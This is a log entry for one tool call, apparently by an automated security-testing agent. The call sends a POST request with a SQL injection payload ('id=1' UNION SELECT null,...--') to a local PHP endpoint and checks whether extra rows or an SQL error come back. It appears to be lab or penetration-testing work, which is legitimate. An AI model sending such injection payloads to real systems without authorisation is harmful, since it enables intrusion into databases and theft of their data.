# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success when HTTP 200 returned; observe if UNION SELECT injects extra rows or causes SQL error","directly_call_identifier":"test_sku_system_sqli_union","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"id=1' UNION SELECT null,null,null,null,null--","content-type":"application/x-www-form-urlencoded","https":"auto","method":"POST","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_system.php"},"identifier":"test_sku_system_sqli_union","next_movements":[{"id":"test_sku_system_sqli_union","op":"doing"}]}
```

